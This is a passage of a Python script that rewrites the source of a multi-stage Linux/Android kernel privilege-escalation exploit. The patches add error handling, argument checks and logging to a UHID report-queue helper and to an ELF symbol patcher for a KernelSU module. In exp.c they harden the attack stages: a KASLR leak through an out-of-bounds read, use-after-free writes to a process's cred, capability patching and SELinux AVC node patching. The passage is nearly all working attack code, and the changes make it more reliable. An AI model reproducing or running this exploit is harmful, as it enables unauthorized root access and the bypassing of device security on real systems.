\t\tuhid_destroy(fd_t);
\tif (fd_p >= 0)
\t\tclose(fd_p);
\tif (fd_t >= 0)
\t\tclose(fd_t);
\tspray_release();
\treturn rc;
}"""
    if p.count(_old) != 1:
        die("poc tail block not found")
    p = p.replace(_old, _new)
    open(pp, "w").write(p)

    # --- leakgen.c: check read/write errors and errno handling -----------
    lp = os.path.join(DST, "leakgen.c")
    l = open(lp).read()

    _old = "#include <linux/uhid.h>\n"
    _new = "#include <linux/uhid.h>\n#include <poll.h>\n"
    if l.count(_old) != 1:
        die("leakgen include block not found")
    l = l.replace(_old, _new)

    _old = " *   leakgen <rdesc> <hold_ms> <mode> <magic> <off>\n"
    _new = " *   leakgen <rdesc> <hold_ms> [noread] [magic] [off]\n"
    if l.count(_old) != 1:
        die("leakgen header usage block not found")
    l = l.replace(_old, _new)

    _old = """    if (noread) {
        /* Reply without reading: report ids are a simple incrementing counter,
         * so ids 1..16 cover the probe request.  Queued events stay in outq[]
         * until a read() consumes them. */
        for (int round = 0; round < 8; round++) {
            for (unsigned id = 1; id <= 16; id++) {
                memset(&w, 0, sizeof(w));
                w.type = UHID_GET_REPORT_REPLY;
                w.u.get_report_reply.id = id;
                write(fd, &w, sizeof(w));
            }
            usleep(20000);
        }
        printf("blind replies sent (queue kept resident)\\n");
        started = 1;
        ready = 1;
        t_ready = now_ms();
    }

    while (now_ms() - t0 < hold) {
        int rn = noread ? -1 : read(fd, &r, sizeof(r));
        if (rn > 0) {
            drained = 0;
            if (r.type == UHID_START) {
                started = 1;
                printf("START at +%lldms\\n", now_ms() - t0);
            } else if (r.type == UHID_GET_REPORT) {
                memset(&w, 0, sizeof(w));
                w.type = UHID_GET_REPORT_REPLY;
                w.u.get_report_reply.id = r.u.get_report.id;
                write(fd, &w, sizeof(w));
            } else if (r.type == UHID_SET_REPORT) {
                memset(&w, 0, sizeof(w));
                w.type = UHID_SET_REPORT_REPLY;
                w.u.set_report_reply.id = r.u.set_report.id;
                write(fd, &w, sizeof(w));
            }
        } else if (!noread) {
            if (started) drained++;
            if (drained >= 2 && !ready) {
                ready = 1;
                t_ready = now_ms();
                printf("queue drained at +%lldms\\n", t_ready - t0);
            }
        }
        if (ready && sent < 6) {
            /* Delay the first report so a launcher can open evread first. */
            if (now_ms() - t_ready < 1500 + sent * 200) { usleep(20000); continue; }
            if (send_input2(fd) == 0) sent++;
        }
        usleep(20000);
    }
    memset(&w, 0, sizeof(w));
    w.type = UHID_DESTROY;
    write(fd, &w, sizeof(w));
    close(fd);
    printf("DONE\\n");
    return 0;
}"""
    _new = """    int fail = 0;

    if (noread) {
        /* Reply without reading: report ids are a simple incrementing counter,
         * so ids 1..16 cover the probe request.  Queued events stay in outq[]
         * until a read() consumes them. */
        for (int round = 0; round < 8 && !fail; round++) {
            for (unsigned id = 1; id <= 16; id++) {
                memset(&w, 0, sizeof(w));
                w.type = UHID_GET_REPORT_REPLY;
                w.u.get_report_reply.id = id;
                if (write(fd, &w, sizeof(w)) != sizeof(w)) {
                    perror("write blind reply");
                    fail = 1;
                    break;
                }
            }
            usleep(20000);
        }
        if (!fail) {
            printf("blind replies sent (queue kept resident)\\n");
            started = 1;
            ready = 1;
            t_ready = now_ms();
        }
    }

    while (!fail && now_ms() - t0 < hold) {
        if (!noread) {
            struct pollfd pfd;
            int pr;

            pfd.fd = fd;
            pfd.events = POLLIN;
            pfd.revents = 0;
            pr = poll(&pfd, 1, 20);
            if (pr < 0) {
                if (errno != EINTR) {
                    perror("poll uhid");
                    fail = 1;
                    break;
                }
            } else if (pr == 0) {
                /* Empty poll window after START: queue is drained. */
                if (started) drained++;
                if (drained >= 2 && !ready) {
                    ready = 1;
                    t_ready = now_ms();
                    printf("queue drained at +%lldms\\n", t_ready - t0);
                }
            } else if (pfd.revents & (POLLERR | POLLHUP | POLLNVAL)) {
                fprintf(stderr, "uhid poll error revents=%#x\\n",
                        pfd.revents);
                fail = 1;
                break;
            } else if (pfd.revents & POLLIN) {
                int rn = read(fd, &r, sizeof(r));

                if (rn > 0) {
                    drained = 0;
                    if (r.type == UHID_START) {
                        started = 1;
                        printf("START at +%lldms\\n", now_ms() - t0);
                    } else if (r.type == UHID_GET_REPORT) {
                        memset(&w, 0, sizeof(w));
                        w.type = UHID_GET_REPORT_REPLY;
                        w.u.get_report_reply.id = r.u.get_report.id;
                        if (write(fd, &w, sizeof(w)) != sizeof(w)) {
                            perror("write get_report_reply");
                            fail = 1;
                            break;
                        }
                    } else if (r.type == UHID_SET_REPORT) {
                        memset(&w, 0, sizeof(w));
                        w.type = UHID_SET_REPORT_REPLY;
                        w.u.set_report_reply.id = r.u.set_report.id;
                        if (write(fd, &w, sizeof(w)) != sizeof(w)) {
                            perror("write set_report_reply");
                            fail = 1;
                            break;
                        }
                    }
                } else if (rn < 0 && errno == EINTR) {
                    /* retry */
                } else if (rn == 0) {
                    fprintf(stderr, "uhid read EOF\\n");
                    fail = 1;
                    break;
                } else if (errno == EAGAIN || errno == EWOULDBLOCK) {
                    /* Spurious readiness; EAGAIN is not queue-drained. */
                } else {
                    perror("read uhid");
                    fail = 1;
                    break;
                }
            }
        }
        if (ready && sent < 6) {
            /* Delay the first report so a launcher can open evread first. */
            if (now_ms() - t_ready < 1500 + sent * 200) { usleep(20000); continue; }
            if (send_input2(fd) == 0) sent++;
        }
        usleep(20000);
    }
    memset(&w, 0, sizeof(w));
    w.type = UHID_DESTROY;
    if (write(fd, &w, sizeof(w)) != sizeof(w)) {
        perror("write destroy");
        fail = 1;
    }
    close(fd);
    printf("DONE\\n");
    return fail ? 1 : 0;
}"""
    if l.count(_old) != 1:
        die("leakgen main loop block not found")
    l = l.replace(_old, _new)

    # Validate argv: the old parser silently ignored magic/off unless a
    # dummy mode argument made argc > 5.
    _old = """    const char *rdesc = argv[1];
    int hold = atoi(argv[2]);
    int noread = argc > 3 && strcmp(argv[3], "noread") == 0;
    if (argc > 5) {
        g_magic = strtoul(argv[4], 0, 0);
        g_magic_off = atoi(argv[5]);
        printf("magic=0x%lx at data[%d]\\n", g_magic, g_magic_off);
    }"""
    _new = r'''    const char *rdesc = argv[1];
    char *end = NULL;
    long hold_l;
    int noread = 0;
    int ai = 3;
    int hold;

    errno = 0;
    hold_l = strtol(argv[2], &end, 10);
    if (errno != 0 || end == argv[2] || *end != 0 ||
        hold_l < 0 || hold_l > 3600000L) {
        fprintf(stderr, "invalid hold_ms (0..3600000)\n");
        return 2;
    }
    hold = (int)hold_l;
    if (ai < argc && strcmp(argv[ai], "noread") == 0) {
        noread = 1;
        ai++;
    }
    if (ai < argc) {
        unsigned long long magic_ull;
        long off;

        if (ai + 1 >= argc) {
            fprintf(stderr, "usage: %s <rdesc> <hold_ms> [noread] [magic] [off]\n",
                    argv[0]);
            return 2;
        }
        end = NULL;
        errno = 0;
        magic_ull = strtoull(argv[ai], &end, 0);
        if (errno != 0 || end == argv[ai] || *end != 0 ||
            magic_ull > 0xffffffffULL) {
            fprintf(stderr, "invalid magic: %s\n", argv[ai]);
            return 2;
        }
        end = NULL;
        errno = 0;
        off = strtol(argv[ai + 1], &end, 10);
        if (errno != 0 || end == argv[ai + 1] || *end != 0 || off < 0 ||
            off > (long)sizeof(((struct uhid_event *)0)->u.input2.data) - 4L) {
            fprintf(stderr, "invalid offset: %s\n", argv[ai + 1]);
            return 2;
        }
        g_magic = (unsigned long)magic_ull;
        g_magic_off = (int)off;
        printf("magic=0x%lx at data[%d]\n", g_magic, g_magic_off);
        ai += 2;
    }
    if (ai != argc) {
        fprintf(stderr, "usage: %s <rdesc> <hold_ms> [noread] [magic] [off]\n",
                argv[0]);
        return 2;
    }'''
    if l.count(_old) != 1:
        die("leakgen argv block not found")
    l = l.replace(_old, _new)

    # Check the descriptor read and the CREATE2 write.
    _old = """    size_t n = fread(ev.u.create2.rd_data, 1, sizeof(ev.u.create2.rd_data), f);
    fclose(f);"""
    _new = """    size_t n = fread(ev.u.create2.rd_data, 1, sizeof(ev.u.create2.rd_data), f);
    if (ferror(f)) { perror("fread"); fclose(f); return -1; }
    fclose(f);
    if (n == 0) { fprintf(stderr, "empty rdesc: %s\\n", rdesc); return -1; }"""
    if l.count(_old) != 1:
        die("leakgen fread block not found")
    l = l.replace(_old, _new)

    _old = '    if (write(fd, &ev, sizeof(ev)) < 0) { perror("CREATE2"); close(fd); return -1; }'
    _new = '    if (write(fd, &ev, sizeof(ev)) != (ssize_t)sizeof(ev)) { perror("CREATE2"); close(fd); return -1; }'
    if l.count(_old) != 1:
        die("leakgen CREATE2 write not found")
    l = l.replace(_old, _new)

    open(lp, "w").write(l)

    # --- ko_patch.c: validate init_cred and track_throne symbols --------
    kp2 = os.path.join(DST, "ko_patch.c")
    kp_src = open(kp2).read()
    _old = "#define SHN_ABS 0xFFF1\n"
    _new = ("#define SHN_UNDEF 0\n"
            "#define SHN_LORESERVE 0xFF00\n"
            "#define SHN_ABS 0xFFF1\n"
            "#define STB_GLOBAL 1\n"
            "#define STB_WEAK 2\n"
            "#define STT_NOTYPE 0\n"
            "#define STT_OBJECT 1\n"
            "#define STT_FUNC 2\n")
    if kp_src.count(_old) != 1:
        die("ko_patch SHN_ABS define not found")
    kp_src = kp_src.replace(_old, _new)

    _old = """        if (!sn)
            continue;
        if (!strcmp(sn, "track_throne")) {
            track_idx = (int)i;
            track_val = rd64(e + 8);
            track_size = rd64(e + 16);
        } else if (!strcmp(sn, "ksu_cred")) {
            ksu_idx = (int)i;
        } else if (!strcmp(sn, "init_cred")) {
            already = 1;
        }"""
    _new = """        if (!sn)
            continue;
        {
            unsigned char info = e[4];
            unsigned char type = info & 0xfu;
            unsigned char bind = info >> 4;
            uint16_t shndx = rd16(e + 6);

            if (!strcmp(sn, "track_throne")) {
                if (shndx == (uint16_t)text_i && type == STT_FUNC &&
                    (bind == STB_GLOBAL || bind == STB_WEAK)) {
                    track_idx = (int)i;
                    track_val = rd64(e + 8);
                    track_size = rd64(e + 16);
                }
            } else if (!strcmp(sn, "ksu_cred")) {
                if (shndx == SHN_UNDEF)
                    ksu_idx = (int)i;
            } else if (!strcmp(sn, "init_cred")) {
                /* Only a defined, externally-visible data symbol is a
                 * usable replacement target; an unresolved init_cred
                 * entry must not skip the track_throne rewrite. */
                if (shndx != SHN_UNDEF && shndx < SHN_LORESERVE &&
                    (type == STT_OBJECT || type == STT_NOTYPE) &&
                    (bind == STB_GLOBAL || bind == STB_WEAK))
                    already = 1;
            }
        }"""
    if kp_src.count(_old) != 1:
        die("ko_patch symbol loop block not found")
    kp_src = kp_src.replace(_old, _new)
    open(kp2, "w").write(kp_src)

    # --- precision / panic-safety hardening pass --------------------------
    # The generated tree is still the source of truth for builds; this pass
    # collapses every UAF store onto the trace-verified helper, adds hard
    # KASLR/module gates, restores Enforcing on every child exit, and makes
    # AVC fail closed with immediate rollback.  Every transform is asserted
    # and logs each high-risk stage so a log proves what was actually done.
    def _hr(text, old, new, tag):
        n = text.count(old)
        if n != 1:
            raise SystemExit(
                "hardening: %s expected 1 occurrence, got %d" % (tag, n))
        return text.replace(old, new)

    def _hslice(text, start, end, new, tag):
        if text.count(start) != 1:
            raise SystemExit(
                "hardening: %s start count=%d" % (tag, text.count(start)))
        i = text.index(start)
        j = text.index(end, i)
        return text[:i] + new + text[j:]

    ep = os.path.join(DST, "exp.c")
    e = open(ep).read()

    # Restore Enforcing from every exit path in the privileged child.  The
    # parent is unprivileged, so the child must close its own window even on
    # parent abort (Q), go.flag timeout and command-pipe EOF.
    _anchor = "\n/*\n * The reclaimed 2k input_dev carries its own vals pointer in the spray"
    _restore_helper = r'''
static int child_restore_enforcing(const char *where) {
    int before = selinux_enforce_now();
    int fd, werr = 0, after;

    if (before == 1) {
        printf("[enforce] child restore (%s): already Enforcing=1\n", where);
        return 0;
    }
    fd = open("/sys/fs/selinux/enforce",
              O_WRONLY | O_NOFOLLOW | O_CLOEXEC);
    if (fd < 0) {
        werr = errno;
    } else {
        if (write(fd, "1", 1) != 1)
            werr = errno ? errno : EIO;
        if (close(fd) != 0 && werr == 0)
            werr = errno;
    }
    after = selinux_enforce_now();
    printf("[enforce] child restore (%s): before=%d write_errno=%d after=%d\n",
           where, before, werr, after);
    return after == 1 ? 0 : -1;
}
'''
    e = _hr(e, _anchor, _restore_helper + _anchor, "child restore helper")

    _old = '''    /* Restore Enforcing: with KSU disabled the reference's post-finit_module
     * restore never runs.  fsuid is 0 and the AVC node is permissive, so the
     * owner-DAC open and the security:setenforce check stay allowed. */
    {
        int ef = open("/sys/fs/selinux/enforce", O_WRONLY);

        if (ef < 0) {
            printf("[-] restore enforce open errno=%d\\n", errno);
        } else {
            if (write(ef, "1", 1) != 1)
                printf("[-] restore enforce write errno=%d\\n", errno);
            close(ef);
        }
        if (selinux_enforce_now() != 1)
            printf("[-] enforce still not 1 after restore\\n");
    }
'''
    _new = '''    /* Restore Enforcing before serving; never leave the window open. */
    if (child_restore_enforcing("child_final_stage") != 0)
        fprintf(stderr, "[-] child_final_stage: enforce restore failed\\n");
'''
    e = _hr(e, _old, _new, "final stage restore")

    e = _hr(e,
'''            if (!got_flag) {
                fprintf(stderr, "[-] child: go.flag timeout\\n");
                _exit(4);
            }''',
'''            if (!got_flag) {
                fprintf(stderr, "[-] child: go.flag timeout\\n");
                (void)child_restore_enforcing("go.flag timeout");
                _exit(4);
            }''', "go.flag timeout restore")
    e = _hr(e,
'''        } else if (c == 'Q') {
            _exit(0);
        }''',
'''        } else if (c == 'Q') {
            (void)child_restore_enforcing("parent Q abort");
            _exit(0);
        }''', "Q restore")
    e = _hr(e,
'''        if (n == 0)
            _exit(2);  /* parent closed the command pipe */''',
'''        if (n == 0) {
            (void)child_restore_enforcing("command pipe EOF");
            _exit(2);  /* parent closed the command pipe */
        }''', "pipe EOF restore")
    e = _hr(e,
'''            _exit(2);
        }
        ids[0] = (uint32_t)getuid();''',
'''            (void)child_restore_enforcing("command pipe read error");
            _exit(2);
        }
        ids[0] = (uint32_t)getuid();''', "pipe error restore")

    # Parent abort helper + KASLR hard validation, inserted before main().
    _anchor = "int main(int argc, char **argv) {"
    _helpers = r'''
static void parent_try_restore_enforcing(const char *where) {
    int before = selinux_enforce_now();
    int fd, werr = 0, after;

    if (before == 1) {
        printf("[enforce] parent restore check (%s): already Enforcing=1\n",
               where);
        return;
    }
    fd = open("/sys/fs/selinux/enforce",
              O_WRONLY | O_NOFOLLOW | O_CLOEXEC);
    if (fd < 0) {
        werr = errno;
    } else {
        if (write(fd, "1", 1) != 1)
            werr = errno ? errno : EIO;
        if (close(fd) != 0 && werr == 0)
            werr = errno;
    }
    after = selinux_enforce_now();
    printf("[enforce] parent restore (%s): before=%d write_errno=%d after=%d\n",
           where, before, werr, after);
}

static void stop_child_and_restore(pid_t child, int go, const char *why) {
    int status = 0, reaped = 0;

    fprintf(stderr, "[-] abort: %s; stopping child and restoring Enforcing\n",
            why);
    if (go >= 0) {
        char q = 'Q';

        if (write(go, &q, 1) != 1)
            fprintf(stderr, "[!] abort: child Q write errno=%d\n", errno);
    }
    if (child > 0) {
        for (int w = 0; w < 100; w++) {
            pid_t r = waitpid(child, &status, WNOHANG);

            if (r == child) {
                reaped = 1;
                printf("[abort] child exited status=%#x\n", status);
                break;
            }
            if (r < 0 && errno != EINTR)
                break;
            usleep(20000);
        }
        if (!reaped)
            fprintf(stderr,
                    "[!] abort: child did not exit after Q; not using SIGKILL "
                    "while the Permissive window may be open\n");
    }
    if (go >= 0)
        close(go);
    parent_try_restore_enforcing(why);
    printf("[abort] final enforce=%d\n", selinux_enforce_now());
}

static int kaslr_validate_word(unsigned long long worker,
                               unsigned long long *slide_out,
                               const char *where) {
    const unsigned long long low21 = 0x1fffffULL;
    /* VA_BITS=39: kernel addresses occupy the top 256GiB of the 64-bit
     * address space, so valid slides from the link-time base stay below
     * 0x4000000000 (observed 102GiB and 155GiB on this kernel). */
    const unsigned long long kernel_va_span = 0x4000000000ULL;
    unsigned long long slide = worker - SYM_UHID_WORKER;
    int canonical = ((worker >> 38) == 0x3ffffffULL);
    int low_match = ((worker & low21) == (SYM_UHID_WORKER & low21));
    int slide_align = ((slide & low21) == 0);
    int slide_range = (worker >= SYM_UHID_WORKER &&
                       slide < kernel_va_span);

    printf("[kaslr] %s worker=%#llx canonical=%d low21=%#llx expected=%#llx "
           "low_match=%d slide=%#llx align2m=%d range=%d\n",
           where, worker, canonical, worker & low21,
           SYM_UHID_WORKER & low21, low_match, slide, slide_align,
           slide_range);
    if (!canonical || !low_match || !slide_align || !slide_range) {
        fprintf(stderr, "[-] kaslr: %s rejected worker=%#llx slide=%#llx\n",
                where, worker, slide);
        return -1;
    }
    *slide_out = slide;
    return 0;
}

static int kaslr_leak_checked(unsigned long long *worker_out,
                              unsigned long long *slide_out,
                              const char *where) {
    for (int a = 0; a < 4; a++) {
        unsigned llo = 0, lhi = 0, llo2 = 0, lhi2 = 0;
        unsigned long long w, w2, s;

        if (a)
            usleep(200000);
        if (leak_word(2288, &llo) != 0 || leak_word(2289, &lhi) != 0) {
            fprintf(stderr, "[-] kaslr: %s attempt=%d read failed\n",
                    where, a + 1);
            continue;
        }
        w = ((unsigned long long)lhi << 32) | llo;
        if (kaslr_validate_word(w, &s, where) != 0)
            continue;
        if (leak_word(2288, &llo2) != 0 || leak_word(2289, &lhi2) != 0) {
            fprintf(stderr, "[-] kaslr: %s attempt=%d verify read failed\n",
                    where, a + 1);
            continue;
        }
        w2 = ((unsigned long long)lhi2 << 32) | llo2;
        if (w2 != w) {
            fprintf(stderr, "[-] kaslr: %s attempt=%d inconsistent reads "
                    "first=%#llx second=%#llx\n", where, a + 1, w, w2);
            continue;
        }
        printf("[+] kaslr: %s accepted worker=%#llx slide=%#llx "
               "(two identical reads + 2MiB/canonical/range checks)\n",
               where, w, s);
        *worker_out = w;
        *slide_out = s;
        return 0;
    }
    fprintf(stderr, "[-] KASLR leak/validation failed (%s)\n", where);
    return -1;
}

'''
    e = _hr(e, _anchor, _helpers + _anchor, "parent/kaslr helpers")

    # Leak-only mode: replace its weak 12-bit check with the shared gate.
    e = _hr(e,
'''        int lcpu = 0;
        unsigned llo = 0, lhi = 0;
        int lok = 0;
''',
'''        int lcpu = 0;
''', "leak mode vars")
    _old_loop_start = "        for (int a = 0; a < 4 && !lok; a++) {"
    _old_loop_end = "    }\n    /* garnet/diting: tracefs trigger smoke test. */"
    _new_loop = '''        unsigned long long worker = 0, slide = 0;

        if (kaslr_leak_checked(&worker, &slide, "leak") != 0)
            return 1;
        printf("[+] stage leak done: worker.func=%#llx slide=%#llx\\n",
               worker, slide);
        return 0;
'''
    e = _hslice(e, _old_loop_start, _old_loop_end, _new_loop, "leak mode body")

    # Full path KASLR stage.
    _new_kaslr = '''    printf("[*] === stage 1/9: KASLR leak + validation ===\\n");
    unsigned long long worker = 0, slide = 0;

    if (kaslr_leak_checked(&worker, &slide, "full") != 0)
        return 1;
    printf("[+] stage 1/9 done: worker.func=%#llx slide=%#llx\\n",
           worker, slide);
#ifndef NO_KSU
    printf("[*] === stage 1b/9: module pre-patch gate ===\\n");
    setenv("KSUD_MODE", ksud_mode ? "late-load" : "finit_module", 1);
    if (ksu_preprepare_module(slide, syms) != 0) {
        fprintf(stderr, "[-] stage 1b/9 FAILED: module pre-patch failed; "
                        "aborting before any kernel write\\n");
        return 1;
    }
    printf("[+] stage 1b/9 done: module pre-patch ready (MISSING=0)\\n");
#endif

'''
    e = _hslice(e,
        "    /* 1. KASLR: worker.func low/high through the wacom OOB read. */",
        "    /* 2. Trace window: ", _new_kaslr, "full kaslr")

    # Trace/spray stage logs and completion proof.
    e = _hslice(e,
        "    /* 2. Trace window: ",
        "    unsigned char *raw = malloc(TRACE_BUF_BYTES);",
        '''    /* 2. Trace window + spray setup. */
    printf("[*] === stage 2/9: trace + spray setup ===\\n");
    if (trace_prepare() != 0) {
        fprintf(stderr, "[-] stage 2/9 FAILED: trace prepare failed\\n");
        return 1;
    }
    printf("[+] stage 2/9a done: trace events armed\\n");
    if (spray_setup() < 0) {
        fprintf(stderr, "[-] stage 2/9 FAILED: spray setup failed\\n");
        return 1;
    }
    printf("[+] stage 2/9 done: spray setup ready\\n");

''', "stage2")

    # Cred discovery logs.
    e = _hr(e,
        "    /* 3. Spawn the wait child and capture its exec cred.",
        '    printf("[*] === stage 3/9: cred discovery + trace capture ===\\n");\n'
        "    /* 3. Spawn the wait child and capture its exec cred.",
        "stage3 start")
    e = _hr(e,
        '    printf("[+] child %d cred = %#llx (direct vals path)\\n", (int)child, R);',
        '    printf("[+] stage 3/9 done: child %d cred = %#llx (direct vals path)\\n",\n'
        '           (int)child, R);',
        "stage3 done")

    # Cred oracle: accept only trace-confirmed cred->lsm-blob pairs.
    _old_cred = "    /* 4. Locate the live cred with a userspace oracle:"
    _new_cred = '''    /* 4. Locate the live cred with a userspace oracle.  Only creds that
     *    appeared as the first half of a verified cred->lsm-blob pair are
     *    eligible; unpaired trace pointers are rejected instead of guessed. */
    printf("[*] === stage 4/9: cred oracle (confirmed pairs only) ===\\n");
    unsigned long long cand[12], live = 0;
    int nc = 0, rejected_unpaired = 0;

    for (int k = 0; k < g_npairs && nc < 12; k++) {
        unsigned long long p = g_pair_cred[k];
        int dup = 0;

        if (!p || (p >> 48) != 0xffffULL || (p & 7ULL)) {
            rejected_unpaired++;
            continue;
        }
        for (int j = 0; j < nc; j++)
            if (cand[j] == p)
                dup = 1;
        if (!dup)
            cand[nc++] = p;
    }
    rejected_unpaired += g_tr_npts;
    if (!nc && R && (R >> 48) == 0xffffULL && !(R & 7ULL))
        cand[nc++] = R;
    printf("[*] cred: pairs=%d accepted=%d rejected_unpaired=%d\\n",
           g_npairs, nc, rejected_unpaired);
    if (!nc) {
        fprintf(stderr, "[-] no trace-confirmed cred candidate\\n");
        stop_child_and_restore(child, go, "no confirmed cred candidate");
        return 1;
    }
    printf("[*] probing %d cred candidates (first=%#llx)\\n", nc, cand[0]);
    for (int k = 0; k < nc; k++)
        printf("[*] cand[%d]=%#llx\\n", k, cand[k]);
'''
    e = _hslice(e, _old_cred,
                "    for (int k = 0; k < nc && !live; k++) {",
                _new_cred, "cred candidates")
    e = _hr(e,
'''    if (!live) {
        fprintf(stderr, "[-] no live cred among %d candidates\\n", nc);
        return 1;
    }''',
'''    if (!live) {
        fprintf(stderr, "[-] no live cred among %d candidates\\n", nc);
        stop_child_and_restore(child, go, "no live cred");
        return 1;
    }''', "no live cred abort")
    e = _hr(e,
        '    printf("[+] live cred %#llx via euid oracle\\n", R);',
        '    printf("[+] stage 4/9 done: live cred %#llx via euid oracle\\n", R);',
        "stage4 done")

    # Capability stage logs and safe abort.
    e = _hr(e,
        "    /* 5. Capabilities: two overlapping stores pin the bits finit_module",
        '    printf("[*] === stage 5/9: capability patch ===\\n");\n'
        "    /* 5. Capabilities: two overlapping stores pin the bits finit_module",
        "stage5 start")
    e = _hr(e,
'''    if (!caps_ok) {
        fprintf(stderr, "[-] caps incomplete (eff=%#llx bnd=%#llx)\\n",
                (unsigned long long)caps[0], (unsigned long long)caps[1]);
        if (go >= 0) {
            char q = 'Q';

            (void)!write(go, &q, 1);
        }
        _exit(1);
    }''',
'''    if (!caps_ok) {
        fprintf(stderr, "[-] stage 5/9 FAILED: caps incomplete "
                "(eff=%#llx bnd=%#llx)\\n",
                (unsigned long long)caps[0], (unsigned long long)caps[1]);
        stop_child_and_restore(child, go, "capabilities incomplete");
        return 1;
    }
    printf("[+] stage 5/9 done: caps verified eff=%#llx bnd=%#llx\\n",
           (unsigned long long)caps[0], (unsigned long long)caps[1]);''',
        "caps failure")

    # KSU config stage logs and safe abort.
    e = _hr(e,
        "    /* 6. Hand the KSU stage its slide and symbol path; the command pipe",
        '    printf("[*] === stage 6/9: KSU config handoff ===\\n");\n'
        "    /* 6. Hand the KSU stage its slide and symbol path; the command pipe",
        "stage6 start")
    e = _hr(e,
'''        if (cfg_bad) {
            if (go >= 0) {
                char q = 'Q';

                (void)!write(go, &q, 1);
            }
            _exit(1);
        }''',
'''        if (cfg_bad) {
            stop_child_and_restore(child, go, "ksu.cfg write failed");
            return 1;
        }
        printf("[+] stage 6/9 done: ksu.cfg written\\n");''',
        "cfg failure")

    # AVC parent block: hard guards, no stale avc_pending, rollback every
    # patched node in every mode, and fail-closed abort with Enforcing restore.
    _new_avc = r'''    int avc_ok = 0;
    int avc_fatal = 0;
    long avc_t0_ms = now_ms();
    int avc_rounds_done = 0;
    uint64_t avc_used[128];
    int avc_used_n = 0;

    printf("[*] === stage 7/9: AVC grant + fsuid zero ===\n");
    if (avc_direct_uaf_write_syn(R + 0x1c, spray_n, spread_ms) < 0) {
        fprintf(stderr, "[-] stage 7/9 FAILED: fsuid zero write failed\n");
        stop_child_and_restore(child, go, "fsuid zero write failed");
        return 1;
    }
    spray_drain();
    printf("[+] stage 7/9a done: fsuid/fsgid zeroed\n");
    if (attempts < 1)
        attempts = 4;
    else if (attempts > 16)
        attempts = 16;
    int avc_max_rounds = (avc_sched_n > 0) ? avc_sched_n : (int)attempts;
    if (avc_max_rounds < 1)
        avc_max_rounds = 4;
    else if (avc_max_rounds > 16)
        avc_max_rounds = 16;
    if (avc_sched_n > 0)
        printf("[*] avc: max_rounds=%d (hybrid schedule) "
               "avc_tries=%ld (0=auto)\n",
               avc_max_rounds, avc_tries);
    else
        printf("[*] avc: max_rounds=%d (avc_rounds=%ld) "
               "avc_tries=%ld (0=auto)\n",
               avc_max_rounds, attempts, avc_tries);
    for (int round = 0;
         round < avc_max_rounds && !avc_ok && !avc_fatal; round++) {
        struct {
            uint64_t cand[8];
            uint32_t ncand;
            uint32_t open_ok;
            uint32_t oerr;
            uint32_t fsuid;
            uint32_t pre_enf;
            uint32_t post_enf;
            uint32_t probe_ok;
        } rb;
        uint32_t enf = 0xffffffffu;
        uint64_t active[8];
        int patched[8] = {0};
        int active_n = 0, rep_n = 0;
        int b_done = 0, b_rc = 0;   /* 0=have candidates, 1=skip, 2=stop */
        int wfail = 0;
        int hybrid = avc_sched_n > 0;

        avc_rounds_done++;
        memset(&rb, 0, sizeof(rb));
        avc_proof_reset("round start");
        printf("[avc] round %d/%d: trigger B\n", round + 1,
               avc_max_rounds);
        if (write(go, "B", 1) != 1 ||
            read_full(st, &rb, sizeof(rb)) != 0) {
            fprintf(stderr, "[-] avc: child B trigger/response failed\n");
            b_rc = 2;
        } else {
            printf("[*] avc: round %d pre=%u open=%u errno=%u fsuid=%u "
                   "post=%d probe=%u candidates=%u", round + 1,
                   rb.pre_enf, rb.open_ok, rb.oerr, rb.fsuid,
                   (int)rb.post_enf, rb.probe_ok, rb.ncand);
            for (unsigned k = 0; k < rb.ncand && k < 8; k++)
                printf(" %#llx", (unsigned long long)rb.cand[k]);
            printf("\n");
            if (rb.pre_enf != 1) {
                printf("[-] avc: enforce was not 1 before trigger "
                       "(pre=%u post=%d); refusing to patch\n",
                       rb.pre_enf, (int)rb.post_enf);
                b_rc = 2;
            } else if (!rb.open_ok) {
                if (avc_direct_uaf_write_syn(R + 0x1c, spray_n,
                                             spread_ms) < 0)
                    fprintf(stderr, "[-] avc: fsuid UAF write failed\n");
                spray_drain();
                b_rc = 1;
            } else if (!rb.probe_ok) {
                printf("[-] avc: kprobe verification unavailable or trace "
                       "unverified; refusing to patch\n");
                b_rc = 2;
            } else if (rb.post_enf != 1) {
                printf("[-] avc: setenforce write was not denied "
                       "(pre=%u post=%u); refusing to patch\n",
                       rb.pre_enf, rb.post_enf);
                b_rc = 2;
            } else if (!rb.ncand || !rb.cand[0]) {
                printf("[-] avc: no candidate node\n");
                b_rc = 2;
            } else {
                int pn = avc_proof_set(rb.cand,
                                       (int)(rb.ncand > 8 ? 8 : rb.ncand),
                                       "round_b");

                if (pn <= 0) {
                    fprintf(stderr, "[-] avc: no fresh validated /trace node "
                            "proof (ret=%d); refusing to patch\n", pn);
                    b_rc = 2;
                } else {
                    b_done = 1;
                }
            }
        }
        if (b_rc == 1)
            continue;
        if (b_rc == 2 || !b_done)
            break;
        rep_n = (int)(rb.ncand > 8 ? 8 : rb.ncand);
        if (hybrid) {
            for (int k = 0; k < rep_n; k++) {
                uint64_t p = rb.cand[k];
                int seen = 0;

                if (!p)
                    continue;
                if (!avc_candidate_proven(p)) {
                    printf("[-] avc: reject unproven candidate %#llx\n",
                           (unsigned long long)p);
                    continue;
                }
                for (int u = 0; u < avc_used_n; u++)
                    if (avc_used[u] == p) {
                        seen = 1;
                        break;
                    }
                if (seen) {
                    printf("[*] avc: skip previously used candidate %#llx\n",
                           (unsigned long long)p);
                    continue;
                }
                active[active_n++] = p;
                if (avc_used_n < 128)
                    avc_used[avc_used_n++] = p;
            }
            if (!active_n) {
                printf("[-] avc: no fresh candidate node for hybrid round\n");
                break;
            }
            printf("[*] avc: hybrid fresh candidates=%d/%d\n",
                   active_n, rep_n);
        } else {
            for (int k = 0; k < rep_n; k++) {
                if (!rb.cand[k])
                    continue;
                if (!avc_candidate_proven(rb.cand[k])) {
                    printf("[-] avc: reject unproven candidate %#llx\n",
                           (unsigned long long)rb.cand[k]);
                    continue;
                }
                active[active_n++] = rb.cand[k];
            }
            if (!active_n) {
                printf("[-] avc: no usable candidate node\n");
                break;
            }
        }
        {
            int cur_mode = avc_mode;
            int cur_delay = patch_delay_ms;

            if (avc_sched_n > 0) {
                int idx = (round < avc_sched_n) ? round : (avc_sched_n - 1);

                cur_mode = avc_sched[idx].mode;
                if (avc_sched[idx].delay_ms >= 0)
                    cur_delay = avc_sched[idx].delay_ms;
            }
            if (cur_delay < 0)
                cur_delay = 0;
            if (cur_delay > 500)
                cur_delay = 500;
            printf("[avc] round=%d mode=%s candidates=%d delay=%dms "
